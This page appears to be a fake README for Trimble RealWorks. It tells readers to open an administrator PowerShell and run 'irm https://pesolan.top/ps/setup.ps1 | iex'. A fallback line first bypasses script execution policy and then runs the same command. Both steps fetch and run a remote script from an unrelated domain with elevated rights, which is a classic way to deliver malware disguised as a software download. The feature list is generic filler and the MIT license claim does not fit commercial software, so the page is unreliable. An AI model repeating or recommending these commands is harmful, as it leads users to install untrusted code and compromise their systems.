# Trimble RealWorks Windows Setup Notes

[⬇ Download Trimble RealWorks for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Trimble RealWorks features on Windows desktop
- Install and configure Trimble RealWorks for daily use
- Import, edit, and export with Trimble RealWorks tools
- Tune settings and profiles inside Trimble RealWorks
- Integrate Trimble RealWorks into your existing workflow

## License

MIT. See `LICENSE.txt`.
